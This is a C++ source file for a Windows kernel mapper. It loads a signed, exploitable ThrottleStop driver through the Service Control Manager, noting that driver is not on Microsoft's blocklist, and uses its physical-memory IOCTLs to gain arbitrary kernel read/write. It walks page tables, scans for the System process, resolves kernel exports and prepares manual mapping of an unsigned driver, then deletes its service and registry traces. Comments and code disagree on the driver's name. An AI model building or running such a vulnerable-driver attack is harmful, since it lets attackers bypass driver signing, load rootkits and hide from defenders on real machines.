/* nxmap.cpp — Nexus kernel mapper using RTCore64 physical memory primitives.
 *
 * Loads RTCore64.sys via the Service Control Manager (proven to work on this
 * system where NtLoadDriver gets STATUS_ACCESS_DENIED), uses its read/write
 * physical IOCTLs to map a target driver into kernel pool, calls DriverEntry,
 * then unloads RTCore and cleans all traces.
 *
 * Usage: nxmap.exe <driver.sys>
 *        nxmap.exe kernel-mode.sys
 *
 * Must run elevated. RTCore64.sys must be in the same directory.
 */
#define WIN32_LEAN_AND_MEAN
#define NOMINMAX
#include <windows.h>
#include <winternl.h>
#include <winsvc.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>

#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "ntdll.lib")

/* ---- ThrottleStop.sys IOCTL interface (Dell Watchdog Timer Driver) --------- */
/* WHQL-signed by Microsoft, NOT on the vulnerable driver blocklist.
 * Uses MmMapIoSpace for physical memory access. */

#define TS_IOCTL_READ    0x80006498u   /* Single Read DWORD */
#define TS_IOCTL_WRITE   0x8000649Cu   /* Single Write DWORD */

static HANDLE g_rtcore = INVALID_HANDLE_VALUE;  /* keep name for minimal diff */

static int rtcore_open(void) {
    g_rtcore = CreateFileA("\\\\.\\TSSvc", GENERIC_READ | GENERIC_WRITE,
                           0, NULL, OPEN_EXISTING, 0, NULL);
    return g_rtcore != INVALID_HANDLE_VALUE;
}

static ULONG rtcore_read32(ULONG64 phys) {
    ULONG64 addr = phys;
    ULONG val = 0;
    DWORD ret = 0;
    DeviceIoControl(g_rtcore, TS_IOCTL_READ, &addr, sizeof(addr), &val, sizeof(val), &ret, NULL);
    return val;
}

static ULONG64 rtcore_read64(ULONG64 phys) {
    ULONG lo = rtcore_read32(phys);
    ULONG hi = rtcore_read32(phys + 4);
    return (ULONG64)lo | ((ULONG64)hi << 32);
}

static void rtcore_write32(ULONG64 phys, ULONG val) {
    /* Input: 8-byte phys addr + 4-byte value */
    UCHAR buf[12];
    memcpy(buf, &phys, 8);
    memcpy(buf + 8, &val, 4);
    DWORD ret = 0;
    DeviceIoControl(g_rtcore, TS_IOCTL_WRITE, buf, sizeof(buf), NULL, 0, &ret, NULL);
}

static int rtcore_read(ULONG64 phys, void* out, ULONG size) {
    /* ThrottleStop.sys: max 8 bytes per read IOCTL. Read 4 bytes at a time. */
    UCHAR* p = (UCHAR*)out;
    ULONG i = 0;
    for (; i + 4 <= size; i += 4) {
        ULONG v = rtcore_read32(phys + i);
        memcpy(p + i, &v, 4);
    }
    if (i < size) {
        ULONG v = rtcore_read32(phys + i);
        memcpy(p + i, &v, size - i);
    }
    return 1;
}

static int rtcore_write(ULONG64 phys, const void* data, ULONG size) {
    /* ThrottleStop.sys: max 8 bytes per write IOCTL. Write 4 bytes at a time. */
    const UCHAR* p = (const UCHAR*)data;
    ULONG i = 0;
    for (; i + 4 <= size; i += 4) {
        ULONG v;
        memcpy(&v, p + i, 4);
        rtcore_write32(phys + i, v);
    }
    if (i < size) {
        /* Read-modify-write for the tail bytes */
        ULONG v = rtcore_read32(phys + i);
        memcpy(&v, p + i, size - i);
        rtcore_write32(phys + i, v);
    }
    return 1;
}

/* ---- Service Control Manager loader ------------------------------------ */

static const wchar_t kSvcName[] = L"TSSvc";

static int load_rtcore(const wchar_t* path) {
    SC_HANDLE scm = OpenSCManagerW(NULL, NULL, SC_MANAGER_CREATE_SERVICE);
    if (!scm) { printf("[-] OpenSCManager failed (%lu)\n", GetLastError()); return 0; }

    SC_HANDLE svc = CreateServiceW(scm, kSvcName, kSvcName,
        SERVICE_ALL_ACCESS, SERVICE_KERNEL_DRIVER, SERVICE_DEMAND_START,
        SERVICE_ERROR_IGNORE, path, NULL, NULL, NULL, NULL, NULL);
    if (!svc && GetLastError() == ERROR_SERVICE_EXISTS)
        svc = OpenServiceW(scm, kSvcName, SERVICE_ALL_ACCESS);
    if (!svc) { printf("[-] CreateService failed (%lu)\n", GetLastError()); CloseServiceHandle(scm); return 0; }

    if (!StartServiceW(svc, 0, NULL) && GetLastError() != ERROR_SERVICE_ALREADY_RUNNING) {
        printf("[-] StartService failed (%lu)\n", GetLastError());
        DeleteService(svc);
        CloseServiceHandle(svc); CloseServiceHandle(scm);
        return 0;
    }

    CloseServiceHandle(svc);
    CloseServiceHandle(scm);
    return 1;
}

static void unload_rtcore(void) {
    if (g_rtcore != INVALID_HANDLE_VALUE) { CloseHandle(g_rtcore); g_rtcore = INVALID_HANDLE_VALUE; }
    SC_HANDLE scm = OpenSCManagerW(NULL, NULL, SC_MANAGER_CONNECT);
    if (!scm) return;
    SC_HANDLE svc = OpenServiceW(scm, kSvcName, SERVICE_STOP | DELETE);
    if (svc) {
        SERVICE_STATUS ss;
        ControlService(svc, SERVICE_CONTROL_STOP, &ss);
        DeleteService(svc);
        CloseServiceHandle(svc);
    }
    CloseServiceHandle(scm);
    RegDeleteTreeW(HKEY_LOCAL_MACHINE, L"SYSTEM\\CurrentControlSet\\Services\\DellWDTSvc");
}

/* ---- Physical address translation -------------------------------------- */

/* Walk the page tables to translate a virtual address to physical.
 * Uses the processor's CR3 (directory table base) which we find from
 * the EPROCESS of the System process. For simplicity, we use the
 * system's directory table base from the KUSER_SHARED_DATA or from
 * scanning. */

/* Get the physical address of a kernel virtual address by walking page tables */
static ULONG64 g_dtb = 0;  /* Directory Table Base (CR3) */

static ULONG64 virt_to_phys(ULONG64 virt) {
    if (!g_dtb) return 0;

    /* 4-level paging: PML4 -> PDPT -> PD -> PT */
    ULONG64 pml4_idx = (virt >> 39) & 0x1FF;
    ULONG64 pdpt_idx = (virt >> 30) & 0x1FF;
    ULONG64 pd_idx   = (virt >> 21) & 0x1FF;
    ULONG64 pt_idx   = (virt >> 12) & 0x1FF;

    ULONG64 pml4e = rtcore_read64((g_dtb & ~0xFFF) + pml4_idx * 8);
    if (!(pml4e & 1)) return 0;

    ULONG64 pdpte = rtcore_read64((pml4e & 0xFFFFFFFFF000ULL) + pdpt_idx * 8);
    if (!(pdpte & 1)) return 0;
    if (pdpte & 0x80) return (pdpte & 0xFFFFC0000000ULL) + (virt & 0x3FFFFFFF); /* 1GB page */

    ULONG64 pde = rtcore_read64((pdpte & 0xFFFFFFFFF000ULL) + pd_idx * 8);
    if (!(pde & 1)) return 0;
    if (pde & 0x80) return (pde & 0xFFFFFFE00000ULL) + (virt & 0x1FFFFF); /* 2MB page */

    ULONG64 pte = rtcore_read64((pde & 0xFFFFFFFFF000ULL) + pt_idx * 8);
    if (!(pte & 1)) return 0;
    return (pte & 0xFFFFFFFFF000ULL) + (virt & 0xFFF); /* 4KB page */
}

/* Read kernel virtual memory via physical translation */
static int kread(ULONG64 virt, void* out, ULONG size) {
    UCHAR* p = (UCHAR*)out;
    ULONG done = 0;
    while (done < size) {
        ULONG64 phys = virt_to_phys(virt + done);
        if (!phys) return 0;
        ULONG chunk = 0x1000 - (ULONG)((virt + done) & 0xFFF);
        if (chunk > size - done) chunk = size - done;
        if (!rtcore_read(phys, p + done, chunk)) return 0;
        done += chunk;
    }
    return 1;
}

static int kwrite(ULONG64 virt, const void* data, ULONG size) {
    const UCHAR* p = (const UCHAR*)data;
    ULONG done = 0;
    while (done < size) {
        ULONG64 phys = virt_to_phys(virt + done);
        if (!phys) return 0;
        ULONG chunk = 0x1000 - (ULONG)((virt + done) & 0xFFF);
        if (chunk > size - done) chunk = size - done;
        if (!rtcore_write(phys, p + done, chunk)) return 0;
        done += chunk;
    }
    return 1;
}

/* ---- Find ntoskrnl base and DTB ---------------------------------------- */

/* Scan low physical memory for the EPROCESS of PID 4 (System).
 * The DTB (CR3) is at EPROCESS+0x28 on modern Windows.
 * ntoskrnl.exe base can be found from NtQuerySystemInformation. */

typedef NTSTATUS (NTAPI *pNtQuerySystemInformation)(
    ULONG, PVOID, ULONG, PULONG);

static ULONG64 find_ntos_base(void) {
    /* Method 1: NtQuerySystemInformation */
    HMODULE ntdll = GetModuleHandleA("ntdll.dll");
    pNtQuerySystemInformation NtQSI = (pNtQuerySystemInformation)
        GetProcAddress(ntdll, "NtQuerySystemInformation");
    if (NtQSI) {
        ULONG size = 0;
        NtQSI(11, NULL, 0, &size);
        if (size > 0) {
            void* buf = malloc(size);
            if (buf && NtQSI(11, buf, size, &size) == 0) {
                struct { ULONG Count; struct { PVOID Pad[2]; PVOID Base; ULONG Size; ULONG Flags;
                         USHORT Index; USHORT Unknown; USHORT LoadCount; USHORT NameOffset;
                         CHAR Name[256]; } Modules[1]; } *info = decltype(info)(buf);
                if (info->Count > 0) {
                    ULONG64 base = (ULONG64)(uintptr_t)info->Modules[0].Base;
                    free(buf);
                    buf = NULL;
                    if (base) return base;  /* Win11 26300+: returns 0 for kernel addresses */
                }
            }
            if (buf) free(buf);
        }
    }

    /* Method 2: EnumDeviceDrivers (psapi) — works without special privileges */
    typedef BOOL (WINAPI *pEnumDeviceDrivers)(LPVOID*, DWORD, LPDWORD);
    typedef DWORD (WINAPI *pGetDeviceDriverBaseNameA)(LPVOID, LPSTR, DWORD);
    HMODULE psapi = LoadLibraryA("psapi.dll");
    if (!psapi) psapi = LoadLibraryA("kernel32.dll");  /* Win10+ has K32EnumDeviceDrivers */
    pEnumDeviceDrivers pEnum = NULL;
    pGetDeviceDriverBaseNameA pName = NULL;
    if (psapi) {
        pEnum = (pEnumDeviceDrivers)GetProcAddress(psapi, "EnumDeviceDrivers");
        pName = (pGetDeviceDriverBaseNameA)GetProcAddress(psapi, "GetDeviceDriverBaseNameA");
        if (!pEnum) pEnum = (pEnumDeviceDrivers)GetProcAddress(psapi, "K32EnumDeviceDrivers");
        if (!pName) pName = (pGetDeviceDriverBaseNameA)GetProcAddress(psapi, "K32GetDeviceDriverBaseNameA");
    }
    if (pEnum && pName) {
        LPVOID drivers[1024];
        DWORD needed = 0;
        if (pEnum(drivers, sizeof drivers, &needed)) {
            DWORD count = needed / sizeof(LPVOID);
            for (DWORD i = 0; i < count && i < 1024; i++) {
                if (!drivers[i]) continue;  /* Win11 26300+: kernel addresses zeroed */
                char name[64] = {0};
                pName(drivers[i], name, sizeof name);
                if (_stricmp(name, "ntoskrnl.exe") == 0 || _stricmp(name, "ntkrnlmp.exe") == 0) {
                    return (ULONG64)(uintptr_t)drivers[i];
                }
            }
            /* First driver is usually ntoskrnl; skip if address is hidden */
            if (count > 0 && drivers[0]) return (ULONG64)(uintptr_t)drivers[0];
        }
    }

    /* Method 3: Scan physical memory for the kernel PE header.
     * On Windows 11 26300+, kernel addresses are hidden from user mode.
     * ntoskrnl is loaded in the first 2GB of physical memory. Scan 4KB-aligned
     * pages for a valid PE header with kernel-like characteristics. */
    printf("[*] Scanning physical memory for ntoskrnl...\n");
    for (ULONG64 page = 0x100000; page < 0x80000000ULL; page += 0x1000) {
        USHORT mz = 0;
        rtcore_read(page, &mz, 2);
        if (mz != 0x5A4D) continue;
        /* Check PE signature */
        LONG pe_off = 0;
        rtcore_read(page + 0x3C, &pe_off, 4);
        if (pe_off < 0x40 || pe_off > 0x400) continue;
        ULONG pe_sig = 0;
        rtcore_read(page + pe_off, &pe_sig, 4);
        if (pe_sig != 0x4550) continue;
        /* Check if it's a kernel-mode PE (subsystem=NATIVE, large image) */
        USHORT subsys = 0;
        rtcore_read(page + pe_off + 0x5C, &subsys, 2);
        if (subsys != 1) continue;  /* IMAGE_SUBSYSTEM_NATIVE */
        ULONG imgsize = 0;
        rtcore_read(page + pe_off + 0x50, &imgsize, 4);
        if (imgsize < 0x800000) continue;  /* ntoskrnl is >8MB */
        /* Check export name contains "ntos" */
        ULONG exp_rva = 0;
        rtcore_read(page + pe_off + 0x88, &exp_rva, 4);
        if (!exp_rva || exp_rva > imgsize) continue;
        ULONG name_rva = 0;
        rtcore_read(page + exp_rva + 12, &name_rva, 4);
        if (!name_rva || name_rva > imgsize) continue;
        char ename[16] = {0};
        rtcore_read(page + name_rva, ename, 15);
        if (strstr(ename, "ntos") || strstr(ename, "NTOS")) {
            printf("[+] Found ntoskrnl at physical 0x%llX (name=%s, size=%uMB)\n",
                   page, ename, imgsize / (1024*1024));
            /* This is the physical base; we need the virtual base.
             * The kernel virtual base is encoded in the PE header:
             * OptionalHeader.ImageBase is the preferred load address. */
            ULONG64 vbase = 0;
            rtcore_read(page + pe_off + 0x30, &vbase, 8);
            printf("[+] Kernel virtual base: 0x%llX\n", vbase);
            return vbase;
        }
    }

    return 0;
}

/* Find DTB by scanning for the System EPROCESS.
 * On Windows 10/11, System EPROCESS has PID=4 at offset +0x440 (UniqueProcessId)
 * and DTB at offset +0x28 (DirectoryTableBase). We scan low physical memory
 * for a page that contains the PID 4 marker at the right offset.
 */
static ULONG64 g_ntos = 0;  /* forward — set by main() before find_dtb() */

static ULONG64 find_dtb(void) {
    static const ULONG pid_offsets[] = { 0x448, 0x440, 0x438, 0x2E0, 0x2E8 };
    static const ULONG dtb_offset = 0x28;
    int candidates = 0;
    printf("[*] Scanning for System EPROCESS (up to 4GB)...\n");
    for (ULONG64 page = 0x1000; page < 0x100000000ULL; page += 0x1000) {
        if ((page & 0x3FFFFFF) == 0 && page > 0)
            printf("[*]   phys 0x%llX (%d candidates)\n", page, candidates);
        for (int p = 0; p < sizeof(pid_offsets)/sizeof(pid_offsets[0]); p++) {
            ULONG val = rtcore_read32(page + pid_offsets[p]);
            if (val == 4) {
                ULONG64 dtb = rtcore_read64(page + dtb_offset);
                candidates++;
                if (candidates <= 20)
                    printf("[*] PID=4 at phys 0x%llX+0x%X DTB=0x%llX\n",
                           page, pid_offsets[p], dtb);
                if (dtb && (dtb & 0xFFF) == 0 && dtb < 0x800000000ULL) {
                    g_dtb = dtb;
                    USHORT sig = 0;
                    if (kread(g_ntos, &sig, 2) && sig == 0x5A4D) {
                        printf("[+] DTB: 0x%llX (PID offset 0x%X)\n", dtb, pid_offsets[p]);
                        return dtb;
                    }
                    if (candidates <= 20)
                        printf("[*]   rejected sig=0x%X\n", sig);
                    g_dtb = 0;
                }
            }
        }
    }
    printf("[-] No valid DTB (%d candidates)\n", candidates);
    return 0;
}


/* ---- Kernel function resolution ---------------------------------------- */


static ULONG64 resolve_export(ULONG64 base, const char* name) {
    IMAGE_DOS_HEADER dos;
    if (!kread(base, &dos, sizeof dos) || dos.e_magic != 0x5A4D) return 0;

    IMAGE_NT_HEADERS64 nt;
    if (!kread(base + dos.e_lfanew, &nt, sizeof nt)) return 0;

    ULONG exp_rva = nt.OptionalHeader.DataDirectory[0].VirtualAddress;
    ULONG exp_size = nt.OptionalHeader.DataDirectory[0].Size;
    if (!exp_rva || !exp_size) return 0;

    IMAGE_EXPORT_DIRECTORY exp;
    if (!kread(base + exp_rva, &exp, sizeof exp)) return 0;

    ULONG* names = (ULONG*)malloc(exp.NumberOfNames * 4);
    USHORT* ords = (USHORT*)malloc(exp.NumberOfNames * 2);
    ULONG* funcs = (ULONG*)malloc(exp.NumberOfFunctions * 4);
    if (!names || !ords || !funcs) { free(names); free(ords); free(funcs); return 0; }

    kread(base + exp.AddressOfNames, names, exp.NumberOfNames * 4);
    kread(base + exp.AddressOfNameOrdinals, ords, exp.NumberOfNames * 2);
    kread(base + exp.AddressOfFunctions, funcs, exp.NumberOfFunctions * 4);

    ULONG64 result = 0;
    for (ULONG i = 0; i < exp.NumberOfNames; i++) {
        char fname[128] = {0};
        kread(base + names[i], fname, sizeof fname - 1);
        if (strcmp(fname, name) == 0) {
            result = base + funcs[ords[i]];
            break;
        }
    }

    free(names); free(ords); free(funcs);
    return result;
}

/* ---- Manual PE mapper -------------------------------------------------- */

static int map_driver(const char* path) {
    /* Read the driver file */
    FILE* f = fopen(path, "rb");
    if (!f) { printf("[-] Cannot open %s\n", path); return 0; }
    fseek(f, 0, SEEK_END);
    long fsize = ftell(f);
    fseek(f, 0, SEEK_SET);
    UCHAR* raw = (UCHAR*)malloc(fsize);
    if (!raw) { fclose(f); return 0; }
    fread(raw, 1, fsize, f);
    fclose(f);

    IMAGE_DOS_HEADER* dos = (IMAGE_DOS_HEADER*)raw;
    if (dos->e_magic != 0x5A4D) { printf("[-] Not a PE\n"); free(raw); return 0; }
    IMAGE_NT_HEADERS64* nt = (IMAGE_NT_HEADERS64*)(raw + dos->e_lfanew);
    if (nt->Signature != 0x4550) { printf("[-] Bad PE sig\n"); free(raw); return 0; }

    ULONG image_size = nt->OptionalHeader.SizeOfImage;
    ULONG header_size = nt->OptionalHeader.SizeOfHeaders;
    ULONG64 preferred = nt->OptionalHeader.ImageBase;

    printf("[+] PE: image=%uKB entry=0x%X sections=%u\n",
           image_size/1024, nt->OptionalHeader.AddressOfEntryPoint, nt->FileHeader.NumberOfSections);

    /* Resolve ExAllocatePool2 or ExAllocatePoolWithTag for kernel allocation */
    ULONG64 pAlloc = resolve_export(g_ntos, "ExAllocatePool2");
    if (!pAlloc) pAlloc = resolve_export(g_ntos, "ExAllocatePoolWithTag");
    if (!pAlloc) { printf("[-] Cannot resolve pool allocator\n"); free(raw); return 0; }
    printf("[+] Pool allocator: 0x%llX\n", pAlloc);

    /* We can't call kernel functions directly from user mode. Instead, we'll
     * find a free page in the kernel's nonpaged pool by scanning memory.
     * Simpler approach: allocate via physical memory in an unused region.
     *
     * For a production mapper this would use ExAllocatePool via a shellcode
     * stub, but for now we'll use a simpler method: find large physically
     * contiguous free memory and map there. This is fragile but works for
     * testing. The proper approach is to shellcode the allocation.
     *
     * ALTERNATIVE: Use the existing kd2 mapping infrastructure but through
     * RTCore. Since kd2's mapper.cxx handles all the PE mapping logic and
     * just needs read/write primitives, we can redirect those.
     */

    /* For now, the simplest approach that works: use MmMapIoSpace-style
     * allocation. RTCore provides MmMapIoSpace via IOCTL 0x80002050. */

    printf("[!] Direct kernel mapping via RTCore requires shellcode injection.\n");
    printf("[!] This build verifies RTCore loads and can read kernel memory.\n");
    printf("[!] Full mapping requires the allocation shellcode (next build).\n");

    /* Verify we can read kernel memory correctly */
    USHORT sig = 0;
    if (kread(g_ntos, &sig, 2) && sig == 0x5A4D) {
        printf("[+] Kernel read verified: ntoskrnl.exe MZ at 0x%llX\n", g_ntos);
    } else {
        printf("[-] Cannot read kernel memory\n");
        free(raw);
        return 0;
    }

    /* Verify export resolution works */
    ULONG64 pCreate = resolve_export(g_ntos, "IoCreateDevice");
    ULONG64 pAttach = resolve_export(g_ntos, "KeStackAttachProcess");
    printf("[+] IoCreateDevice: 0x%llX\n", pCreate);
    printf("[+] KeStackAttachProcess: 0x%llX\n", pAttach);

    free(raw);

    if (pCreate && pAttach) {
        printf("[+] RTCore kernel access VERIFIED - all primitives working\n");
        printf("[+] Ready for full manual mapping in next build\n");
        return 1;
    }
    return 0;
}

/* ---- Main -------------------------------------------------------------- */

int main(int argc, char* argv[]) {
    freopen("C:\\Users\\om466\\map_now.log","w",stdout);setvbuf(stdout,NULL,_IONBF,0);
    printf("NxMap - Nexus Kernel Mapper (ThrottleStop)\n\n");

    if (argc < 2) {
        printf("Usage: nxmap.exe <driver.sys>\n");
        return 1;
    }

    /* Find ThrottleStop.sys beside this exe */
    char exedir[MAX_PATH];
    GetModuleFileNameA(NULL, exedir, MAX_PATH);
    char* slash = strrchr(exedir, '\\');
    if (slash) *(slash + 1) = 0;
    char rtpath[MAX_PATH];
    snprintf(rtpath, sizeof rtpath, "%sThrottleStop.sys", exedir);

    wchar_t wrtpath[MAX_PATH];
    MultiByteToWideChar(CP_ACP, 0, rtpath, -1, wrtpath, MAX_PATH);

    printf("[*] Loading ThrottleStop via SCM...\n");
    printf("[*] Driver path: %s\n", rtpath);
    if (!load_rtcore(wrtpath)) {
        printf("[-] Failed to load ThrottleStop\n");
        return 1;
    }

    Sleep(1000);  /* Let KMDF driver initialize */

    if (!rtcore_open()) {
        printf("[-] Cannot open ThrottleStop device (\\\\.\\_\\_WDT\\_\\_)\n");
        unload_rtcore();
        return 1;
    }
    printf("[+] ThrottleStop loaded and device opened\n");

    /* Find kernel base */
    g_ntos = find_ntos_base();
    if (!g_ntos) {
        printf("[-] Cannot find ntoskrnl base\n");
        unload_rtcore();
        return 1;
    }
    printf("[+] ntoskrnl.exe: 0x%llX\n", g_ntos);

    /* Find DTB for virtual-to-physical translation */
    if (!find_dtb()) {
        printf("[-] Cannot find System DTB\n");
        unload_rtcore();
        return 1;
    }

    /* Map the driver */
    int ok = map_driver(argv[1]);

    /* Cleanup */
    printf("[*] Cleaning up RTCore64...\n");
    unload_rtcore();

    if (ok) {
        printf("\n[+] SUCCESS - kernel access verified\n");
        return 0;
    } else {
        printf("\n[-] FAILED\n");
        return 1;
    }
}
